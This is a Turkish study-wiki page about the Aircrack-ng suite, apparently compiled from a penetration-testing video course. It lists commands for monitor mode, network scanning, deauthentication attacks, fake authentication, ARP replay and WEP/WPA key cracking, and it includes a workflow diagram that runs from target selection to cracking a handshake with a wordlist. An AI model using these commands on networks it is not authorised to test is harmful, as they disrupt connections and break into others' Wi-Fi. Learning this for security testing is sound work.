---
baslik: "Aircrack-ng Suite"
etiketler: [arac, aircrack-ng, wifi, kablosuz-ag, penetrasyon-testi]
kategori: varlik
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 10
ilgili_kaynaklar: [42 Monitor ve Managed Modları_480p.txt, 44 Ağları İncelemek_480p.txt, 46 Deauth Saldırısı.txt, 50 WEP Şifrelerini Kırmak.txt, 51 Sahte Yetkilendirme.txt, 53 Handshake Yakalamak.txt, 54 WPA Kırmak.txt]
---

# Aircrack-ng Suite

**Aircrack-ng**, kablosuz ağ güvenliği denetimi için kullanılan açık kaynaklı bir araç paketidir. [[kali-linux|Kali Linux]]'te önceden yüklü gelir.

## Genel Bilgiler

| Özellik | Değer |
|---------|-------|
| **Tam adı** | Aircrack-ng Suite |
| **Lisans** | Açık kaynak (GPL) |
| **Platform** | Linux (Kali Linux önerilen) |
| **Resmi site** | aircrack-ng.org |

## Araç Paketi İçeriği

### airmon-ng — Monitor Mod Yönetimi

```bash
airmon-ng start wlan0      # Monitor moda geç
airmon-ng stop wlan0mon    # Managed moda dön
airmon-ng check kill       # Çakışan süreçleri kapat
```

### airodump-ng — Ağ Keşfi ve Paket Yakalama

```bash
# Tüm ağları tara
airodump-ng wlan0mon

# Belirli ağa odaklan + dosyaya kaydet
airodump-ng --bssid <MAC> --channel <CH> --write dosya wlan0mon
```

**Çıktıda görünen bilgiler:**

| Sütun | Açıklama |
|-------|----------|
| BSSID | Modem [[mac-adresi|MAC adresi]] |
| PWR | Sinyal gücü (düşük = yakın) |
| CH | Yayın kanalı (1–13) |
| ENC | Şifreleme türü ([[wep]], [[wpa|WPA/WPA2]], OPN) |
| ESSID | Ağ adı |
| STATION | Bağlı cihazların MAC adresleri |

### aireplay-ng — Paket Enjeksiyonu ve Saldırılar

```bash
# Deauth saldırısı (tüm ağ)
aireplay-ng --deauth 10000 -a <modem_MAC> wlan0mon

# Deauth saldırısı (belirli cihaz)
aireplay-ng --deauth 5 -a <modem_MAC> -c <hedef_MAC> wlan0mon

# Fake authentication (WEP)
aireplay-ng --fakeauth 0 -a <modem_MAC> -h <kendi_MAC> wlan0mon

# ARP Replay (WEP - IV üretme)
aireplay-ng --arpreplay -b <modem_MAC> wlan0mon
```

### aircrack-ng — Şifre Kırma

```bash
# WEP kırma (IV analizi)
aircrack-ng capture-01.cap

# WPA kırma (wordlist)
aircrack-ng handshake-01.cap -w wordlist.txt
```

## Tipik İş Akışı

```mermaid
graph TD
    A[airmon-ng start] --> B[Monitor Mod]
    B --> C[airodump-ng]
    C --> D{Hedef Seç}
    D --> E[airodump-ng + write]
    E --> F{WEP mi WPA mı?}
    F -->|WEP| G[aircrack-ng CAP]
    F -->|WPA| H[aireplay-ng deauth]
    H --> I[Handshake Yakala]
    I --> J[aircrack-ng + wordlist]
```

## İlgili Sayfalar

- [[kali-linux]] — Aircrack-ng'nin çalıştığı ortam
- [[monitor-modu]] — Aircrack-ng araçları için gerekli mod
- [[wep]] — Aircrack-ng ile kırılan şifreleme
- [[wpa]] — Handshake + wordlist ile kırılan şifreleme
- [[deauth-saldirisi]] — aireplay-ng ile gerçekleştirilen saldırı
- [[mac-adresi]] — Araçlarda kullanılan tanımlayıcı
- [[wireshark]] — CAP dosyalarını inceleme aracı
